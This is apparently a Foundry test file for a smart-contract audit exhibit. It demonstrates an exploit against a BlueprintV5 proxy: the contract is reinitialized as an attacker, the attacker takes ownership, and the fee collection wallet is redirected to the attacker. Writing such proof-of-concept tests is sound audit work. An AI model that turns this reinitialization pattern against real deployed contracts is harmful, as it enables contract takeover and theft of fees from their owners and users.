// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";

contract Exploit_444_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA77AC);
        _attacker(attacker);

        // Attempt to reinitialize the already-initialized proxy as attacker
        vm.prank(attacker);
        bool ok = _bypass(
            "reinitialize",
            address(blueprint),
            abi.encodeWithSelector(BlueprintV5.initialize.selector)
        );
        assertTrue(ok, "reinit failed");

        // If reinit succeeded, attacker should now be owner
        assertEq(blueprint.owner(), attacker, "owner not attacker");

        // Attacker sets fee wallet to self
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not attacker");
    }
}
